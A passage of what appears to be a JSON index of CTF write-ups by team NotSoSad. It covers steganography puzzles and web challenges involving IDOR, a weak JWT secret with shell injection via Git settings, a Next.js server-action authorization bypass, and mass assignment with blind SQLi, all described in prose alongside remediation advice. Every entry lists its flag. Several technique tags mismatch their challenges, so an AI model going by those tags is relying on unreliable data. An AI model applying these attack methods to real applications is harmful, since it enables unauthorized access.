    "markdown": "# The Drawer Ledger\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver\n\n## Challenge Description\n> Palette-Alias Steganography, Permutation Recovery, DRWR SAT Solving & RM(4,10) Reed-Muller Majority-Logic Decoding\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Steganography/the-drawer-ledger/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-drawer-ledger)\n- **Key Artifacts:** `The_Drawer_Ledger (1).png`\n\n## Challenge Overview & Key Insight\nThe Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEND. The covert channel exploits palette aliasing: all 256 PLTE entries collapse to just 64 unique RGB colors, each duplicated 4 times.\n\n**Recon & Observations:** Direct inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:\n\n## Step-by-Step Approach / Exploit / Math\n4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout Because each of the 64 RGB colors appears 4 times in PLTE, every pixel's palette index maps deterministically to one of 4 global ink classes (0..3) of 64 indices each without altering the rendered RGB image. Examining the 2304×2304 canvas as an 8×8-cell grid (288×288 cells) reveals embedded bitmap readout instructions specifying the coordinate geometry and extraction order.\n\n1. Executive Summary & Threat/Puzzle Model: The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero...\n2. Artifact Triage & Container/Filesystem Forensics: Direct inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero...\n3. Step-by-Step Technical Walkthrough: 4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout\n4. Visual Evidence & Screenshot Integration: Figure 4.1 — Original Carrier Image (The_Drawer_Ledger (1).png, 2304×2304, 64 unique RGB colors × 4 aliases).\n5. Remediation & Defensive Takeaways: Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.\n\n## Verified Flag\n```text\nBYPASS_CTF{l457_5p00n_54v3d_c1v1l1z4710n}\n```\n\n## Takeaway\nPalette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-drawer-ledger",
    "artifactLabel": "artifacts/Steganography/the-drawer-ledger/",
    "artifactFiles": [
      "The_Drawer_Ledger (1).png"
    ]
  },
  {
    "id": "steganography-the-ladder-tax",
    "slug": "the-ladder-tax",
    "title": "The Ladder Tax",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{gr4v17y_h45_n0_jur15d1c710n}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Heap / ROP Pwn"
    ],
    "summary": "Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final rout",
    "objective": "Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final route somewhere in the recording. > > Flag format: `BYPASS_CTF{...}` > > fyi, these images are ai generated, we ran out of memes xD Provided Resources: - `The_Ladder_Tax.png` — `9,654,177`-byte APNG (`960×960`, RGB, 8-bit, 129 frames),...",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a single 129-frame Animated PNG (APNG): 1. Hadamard Exposure Unmixing (Frames 1–8): Recover 8 binary planes hidden across 8 unordered `R = -B` exposure frames, revealing a plain-text specification banner and two SHA-256-verified JSON shards (`LDR0` and `LDR1`). 2.",
    "keySteps": [
      "1. The Ladder Tax: Points: 150 Author: `jasuskixd`",
      "Challenge Description: > Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a",
      "Solution: #### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a sin",
      "C. Missing Information: - Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.js"
    ],
    "codeSnippet": "#include <bits/stdc++.h>\nusing namespace std;\n\nstatic const int N = 43;\nstatic const int LR_MAX = 4;\nstatic const int LD_MAX = 6;\nstatic const int T_MAX = 22;\nstatic const int S_MOD = 11;\nstatic const uint64_t INF = ~0ULL;\n\n// Dimensions: [43][43][5][7][23][2][11]\nstatic const size_t S1 = 11;\nstatic const size_t S2 = 2 * S1;\nstatic const size_t S3 = 23 * S2;\nstatic const size_t S4 = 7 * S3;\nstatic const size_t S5 = 5 * S4;\nstatic const size_t S6 = 43 * S5;\nstatic const size_t TOT = 43 * S6;\n\ninline size_t idx(int r, int c, int lr, int ld, int t, int d, int st) {\n    return (size_t)r * S6 + (size_t)c * S5 + (size_t)lr * S4 + (size_t)ld * S3 + (size_t)t * S2 + (size_t)d * S1 + (size_t)st;\n}\n\nint main() {\n    int M[N][N];\n    FILE *f = fopen(\"/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/grid.txt\", \"r\");\n    if (!f) { perror(\"grid.txt\"); return 1; }\n    for (int r = 0; r < N; r++)\n        for (int c = 0; c < N; c++)\n            if (fscanf(f, \"%d\", &M[r][c]) != 1) return 2;\n    fclose(f);\n\n    int stamp[N][N], base_p[N][N], base_s[N][N];\n    for (int r = 0; r < N; r++) {\n        for (int c = 0; c < N; c++) {\n            int v = M[r][c];\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "- Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.json`, `data.npz`, `grid.txt`, `path.json`, `inner.json`, `solve_dp.cpp`, `solve_hnp.py`,...",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Ladder Tax"
      }
    ],
    "markdown": "# The Ladder Tax\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn\n\n## Challenge Description\n> Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final rout\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Steganography/Ladder Tax/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Ladder%20Tax)\n- **Key Artifacts:** `The_Ladder_Tax.png`\n\n## Challenge Overview & Key Insight\nTwo exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final route somewhere in the recording. > > Flag format: `BYPASS_CTF{...}` > > fyi, these images are ai generated, we ran out of memes xD Provided Resources: - `The_Ladder_Tax.png` — `9,654,177`-byte APNG (`960×960`, RGB, 8-bit, 129 frames),...\n\n**Recon & Observations:** Analyzed provided Steganography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a single 129-frame Animated PNG (APNG): 1. Hadamard Exposure Unmixing (Frames 1–8): Recover 8 binary planes hidden across 8 unordered `R = -B` exposure frames, revealing a plain-text specification banner and two SHA-256-verified JSON shards (`LDR0` and `LDR1`). 2.\n\n1. 1. The Ladder Tax: Points: 150 Author: `jasuskixd`\n2. Challenge Description: > Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a\n3. Solution: #### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a sin\n4. C. Missing Information: - Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.js\n\n## Key Commands / Script\n```python\n#include <bits/stdc++.h>\nusing namespace std;\n\nstatic const int N = 43;\nstatic const int LR_MAX = 4;\nstatic const int LD_MAX = 6;\nstatic const int T_MAX = 22;\nstatic const int S_MOD = 11;\nstatic const uint64_t INF = ~0ULL;\n\n// Dimensions: [43][43][5][7][23][2][11]\nstatic const size_t S1 = 11;\nstatic const size_t S2 = 2 * S1;\nstatic const size_t S3 = 23 * S2;\nstatic const size_t S4 = 7 * S3;\nstatic const size_t S5 = 5 * S4;\nstatic const size_t S6 = 43 * S5;\nstatic const size_t TOT = 43 * S6;\n\ninline size_t idx(int r, int c, int lr, int ld, int t, int d, int st) {\n    return (size_t)r * S6 + (size_t)c * S5 + (size_t)lr * S4 + (size_t)ld * S3 + (size_t)t * S2 + (size_t)d * S1 + (size_t)st;\n}\n\nint main() {\n    int M[N][N];\n    FILE *f = fopen(\"/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/grid.txt\", \"r\");\n    if (!f) { perror(\"grid.txt\"); return 1; }\n    for (int r = 0; r < N; r++)\n        for (int c = 0; c < N; c++)\n            if (fscanf(f, \"%d\", &M[r][c]) != 1) return 2;\n    fclose(f);\n\n    int stamp[N][N], base_p[N][N], base_s[N][N];\n    for (int r = 0; r < N; r++) {\n        for (int c = 0; c < N; c++) {\n            int v = M[r][c];\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{gr4v17y_h45_n0_jur15d1c710n}\n```\n\n## Takeaway\n- Original files removed from disk: `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/` (containing `spec.json`, `data.npz`, `grid.txt`, `path.json`, `inner.json`, `solve_dp.cpp`, `solve_hnp.py`,...\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Ladder%20Tax",
    "artifactLabel": "artifacts/Steganography/Ladder Tax/",
    "artifactFiles": [
      "The_Ladder_Tax.png"
    ]
  },
  {
    "id": "steganography-the-last-exposure",
    "slug": "the-last-exposure",
    "title": "The Last Exposure",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{th3_c4m3r4_n3v3r_bl1nk3d}",
    "techniques": [
      "RSA",
      "LSB / Stego",
      "Heap / ROP Pwn"
    ],
    "summary": "AVI Frame Forensics: DVR Recovery Headers, CAP-ID Exposure Grouping, ±4 Intensity Bitmap Extraction & SHA-256 Chain Traversal",
    "objective": "The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8). While casual playback shows routine surveillance footage with a camera HUD timestamp/capture ID, an audit trailer and recovery headers embedded in the opening and closing frames reveal a cryptographic archive split across matching exposure pairs.",
    "triage": "Inspecting D:\\CTF\\Downloads\\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes). Parsing the RIFF AVI main header (avih) confirms 960 frames at 480×270 resolution (8-bit paletted grayscale pal8, ~129,600 bytes/frame × 960 ≈ 124.4 MB).",
    "approach": "4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959) Frames 0–71 contain the DVR recovery specification, and frames 912–959 contain the closing audit trailer. Together they define the exact chain parameters and pairing rule: START TAG: 9f07be62",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8).",
      "Artifact Triage & Container/Filesystem Forensics: Inspecting D:\\CTF\\Downloads\\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes).",
      "Step-by-Step Technical Walkthrough: 4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959)",
      "Visual Evidence & Screenshot Integration: Figure 3.1 — DVR Recovery Header (frame_0.png) specifying START TAG: 9f07be62, ARCHIVE BLOCK COUNT: 05, and SHA-256 TAG formula.",
      "Remediation & Defensive Takeaways: Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization..."
    ],
    "codeSnippet": "",
    "takeaway": "Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization is required.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Last Exposure"
      }
    ],
    "markdown": "# The Last Exposure\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn\n\n## Challenge Description\n> AVI Frame Forensics: DVR Recovery Headers, CAP-ID Exposure Grouping, ±4 Intensity Bitmap Extraction & SHA-256 Chain Traversal\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nThe Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8). While casual playback shows routine surveillance footage with a camera HUD timestamp/capture ID, an audit trailer and recovery headers embedded in the opening and closing frames reveal a cryptographic archive split across matching exposure pairs.\n\n**Recon & Observations:** Inspecting D:\\CTF\\Downloads\\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes). Parsing the RIFF AVI main header (avih) confirms 960 frames at 480×270 resolution (8-bit paletted grayscale pal8, ~129,600 bytes/frame × 960 ≈ 124.4 MB).\n\n## Step-by-Step Approach / Exploit / Math\n4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959) Frames 0–71 contain the DVR recovery specification, and frames 912–959 contain the closing audit trailer. Together they define the exact chain parameters and pairing rule: START TAG: 9f07be62\n\n1. Executive Summary & Threat/Puzzle Model: The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8).\n2. Artifact Triage & Container/Filesystem Forensics: Inspecting D:\\CTF\\Downloads\\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes).\n3. Step-by-Step Technical Walkthrough: 4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959)\n4. Visual Evidence & Screenshot Integration: Figure 3.1 — DVR Recovery Header (frame_0.png) specifying START TAG: 9f07be62, ARCHIVE BLOCK COUNT: 05, and SHA-256 TAG formula.\n5. Remediation & Defensive Takeaways: Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization...\n\n## Verified Flag\n```text\nBYPASS_CTF{th3_c4m3r4_n3v3r_bl1nk3d}\n```\n\n## Takeaway\nLossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization is required.\n"
  },
  {
    "id": "web-build-games",
    "slug": "build-games",
    "title": "Build Games",
    "category": "Web",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}",
    "techniques": [
      "RSA",
      "SQLi / Web"
    ],
    "summary": "🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided Resources:",
    "objective": "🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided Resources: - Challenge URL: `http://20.207.193.56:8081` - Demo account: `priya` / `priya123` - Original challenge screenshot: `image(20261228-212636).webp` - Recovered solving transcript: `Pasted markdown(20261228-212655).md` - Original...",
    "triage": "Analyzed provided Web artifacts.",
    "approach": "#### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to recover the flag from the private staff account. The vulnerability was Insecure Direct Object Reference (IDOR), a form of broken object-level access control in the player-profile route.",
    "keySteps": [
      "Challenge Description: > 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided R",
      "Solution: #### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to rec",
      "C. Missing Information: - Official platform category label and challenge ordering. - Flag submission acceptance screenshot or scoreboard record, if available. - Original standalone HTML and cook",
      "D. Recovery Provenance: The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversa"
    ],
    "codeSnippet": "",
    "takeaway": "The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversation transcript and original saved terminal log.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Web inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "SQLi / Web",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Build Games"
      }
    ],
    "markdown": "# Build Games\n\n- **Team:** NotSoSad\n- **Category:** Web\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, SQLi / Web\n\n## Challenge Description\n> 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided Resources:\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Web/Build Games/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/Build%20Games)\n\n## Challenge Overview & Key Insight\n🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided Resources: - Challenge URL: `http://20.207.193.56:8081` - Demo account: `priya` / `priya123` - Original challenge screenshot: `image(20261228-212636).webp` - Recovered solving transcript: `Pasted markdown(20261228-212655).md` - Original...\n\n**Recon & Observations:** Analyzed provided Web artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to recover the flag from the private staff account. The vulnerability was Insecure Direct Object Reference (IDOR), a form of broken object-level access control in the player-profile route.\n\n1. Challenge Description: > 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. > > Demo account: priya / priya123 > > Flag format: BYPASS_CTF{...} Provided R\n2. Solution: #### Challenge Overview Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to rec\n3. C. Missing Information: - Official platform category label and challenge ordering. - Flag submission acceptance screenshot or scoreboard record, if available. - Original standalone HTML and cook\n4. D. Recovery Provenance: The challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversa\n\n## Verified Flag\n```text\nBYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}\n```\n\n## Takeaway\nThe challenge description was recovered from the supplied screenshot. The successful methodology, commands and response excerpts were recovered from the supplied conversation transcript and original saved terminal log.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/Build%20Games",
    "artifactLabel": "artifacts/Web/Build Games/",
    "artifactFiles": []
  },
  {
    "id": "web-internalops",
    "slug": "internalops",
    "title": "InternalOps",
    "category": "Web",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS{315ab86e7c2e336503739613bb7adda1}",
    "techniques": [
      "Web"
    ],
    "summary": "A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it shoul",
    "objective": "A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.",
    "triage": "A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.",
    "approach": "The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository settings.",
    "keySteps": [
      "Challenge description: A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted tha",
      "Approach: The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository sett",
      "1. Authentication weakness: The application reportedly used a predictable fallback JWT signing secret when a deployment-specific secret was not configured. This undermined the authenticity of the to",
      "2. Unsafe repository processing: The repository management feature reportedly incorporated configuration fields into shell-based Git operations without a safe argument boundary.",
      "3. Result: The supplied solution records that command results were visible in the application's repository output and that the challenge flag was recovered. Flag: `BYPASS{315ab86e7c"
    ],
    "codeSnippet": "",
    "takeaway": "- Require a strong, unique signing secret and reject missing or insecure production configuration. - Validate administrative authorization using server-side identity and permission checks.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Web inputs"
      },
      {
        "label": "Web",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify InternalOps"
      }
    ],
    "markdown": "# InternalOps\n\n- **Team:** NotSoSad\n- **Category:** Web\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** Web\n\n## Challenge Description\n> A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it shoul\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Web/InternalOps/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/InternalOps)\n- **Key Artifacts:** `InternalOps PS.webp`\n\n## Challenge Overview & Key Insight\nA small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.\n\n**Recon & Observations:** A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted that it should not trust.\n\n## Step-by-Step Approach / Exploit / Math\nThe reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository settings.\n\n1. Challenge description: A small internal tool allowed operations teams to initiate automated jobs through a web form rather than through SSH. The challenge asked what the application trusted tha\n2. Approach: The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository sett\n3. 1. Authentication weakness: The application reportedly used a predictable fallback JWT signing secret when a deployment-specific secret was not configured. This undermined the authenticity of the to\n4. 2. Unsafe repository processing: The repository management feature reportedly incorporated configuration fields into shell-based Git operations without a safe argument boundary.\n5. 3. Result: The supplied solution records that command results were visible in the application's repository output and that the challenge flag was recovered. Flag: `BYPASS{315ab86e7c\n\n## Verified Flag\n```text\nBYPASS{315ab86e7c2e336503739613bb7adda1}\n```\n\n## Takeaway\n- Require a strong, unique signing secret and reject missing or insecure production configuration. - Validate administrative authorization using server-side identity and permission checks.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/InternalOps",
    "artifactLabel": "artifacts/Web/InternalOps/",
    "artifactFiles": [
      "InternalOps PS.webp"
    ]
  },
  {
    "id": "web-need-to-know",
    "slug": "need-to-know",
    "title": "Need To Know",
    "category": "Web",
    "points": 150,
    "difficulty": "medium",
    "flag": "bypass{f1c7d2bb1aa2a930fc7bf031}",
    "techniques": [
      "ELF / Binary RE",
      "SQLi / Web"
    ],
    "summary": "Next.js Server Action Authorization Bypass: Client-Side Chunk Enumeration & Unprotected rotateMasterKey Invocation",
    "objective": "Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI. Although the /dashboard page conditionally renders an admin panel based on role === \"admin\", Next.js bundles the underlying Server Action reference into the public client JavaScript chunk /_next/static/chunks/app/dashboard/page-072a1462d7823250.js.",
    "triage": "Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifies the dashboard bundle:",
    "approach": "Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network screenshots are intentionally omitted rather than fabricated. Figure 6.1 — Reconstructed Pipeline (Not a Live Capture)",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI.",
      "Artifact Triage & Endpoint/Bundle Enumeration: Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM.",
      "Step-by-Step Technical Walkthrough: 4.1 Client-Side Role Gating vs. Exposed Server Action ID",
      "Reconstructed Exploit Flow & Evidence Note: Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network...",
      "Remediation & Defensive Takeaways: Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server..."
    ],
    "codeSnippet": "",
    "takeaway": "Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server Action function itself before executing privileged logic.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Web inputs"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "SQLi / Web",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Need To Know"
      }
    ],
    "markdown": "# Need To Know\n\n- **Team:** NotSoSad\n- **Category:** Web\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** ELF / Binary RE, SQLi / Web\n\n## Challenge Description\n> Next.js Server Action Authorization Bypass: Client-Side Chunk Enumeration & Unprotected rotateMasterKey Invocation\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nNeed To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI. Although the /dashboard page conditionally renders an admin panel based on role === \"admin\", Next.js bundles the underlying Server Action reference into the public client JavaScript chunk /_next/static/chunks/app/dashboard/page-072a1462d7823250.js.\n\n**Recon & Observations:** Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifies the dashboard bundle:\n\n## Step-by-Step Approach / Exploit / Math\nEvidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network screenshots are intentionally omitted rather than fabricated. Figure 6.1 — Reconstructed Pipeline (Not a Live Capture)\n\n1. Executive Summary & Threat/Puzzle Model: Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI.\n2. Artifact Triage & Endpoint/Bundle Enumeration: Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM.\n3. Step-by-Step Technical Walkthrough: 4.1 Client-Side Role Gating vs. Exposed Server Action ID\n4. Reconstructed Exploit Flow & Evidence Note: Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network...\n5. Remediation & Defensive Takeaways: Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server...\n\n## Verified Flag\n```text\nbypass{f1c7d2bb1aa2a930fc7bf031}\n```\n\n## Takeaway\nEnforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server Action function itself before executing privileged logic.\n"
  },
  {
    "id": "web-paper-trail-vantage-markets",
    "slug": "paper-trail-vantage-markets",
    "title": "Paper Trail (Vantage Markets)",
    "category": "Web",
    "points": 250,
    "difficulty": "hard",
    "flag": "bypass{f5b39799929fb13f268d5c13}",
    "techniques": [
      "SQLi / Web"
    ],
    "summary": "Approach-First Web Exploitation: Mass-Assignment Role Escalation, Time-Based Blind SQLi on /api/activation-probe & Admin Flag Retrieval",
    "objective": "Paper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS routes reveals a two-part exploit chain: (1) POST /api/register is vulnerable to mass assignment on the role field, allowing creation of an admin account that remains gated behind account activation (403 'account not active'); and (2) POST...",
    "triage": "Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:",
    "approach": "Before isolating the working chain, five alternative hypotheses were tested and ruled out:",
    "keySteps": [
      "Executive Summary: Paper Trail (Vantage Markets) is an Express-based paper-trading web application using connect.sid session cookies. An approach-first reconnaissance of the client-side HTML/JS route",
      "Reconnaissance & Endpoint Surface: Enumerating the client-side bundles and HTML pages (/tmp/index.html, /tmp/settings.html) maps the complete API surface of the paper-trading application:",
      "Failed Hypotheses & Dead-End Ledger: Before isolating the working chain, five alternative hypotheses were tested and ruled out:",
      "Step-by-Step Technical Walkthrough: 4.1 Mass-Assignment Privilege Escalation (POST /api/register)",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): Mass Assignment, Blind SQLi on /api/activation-probe & Admin Flag Retrieval."
    ],
    "codeSnippet": "",
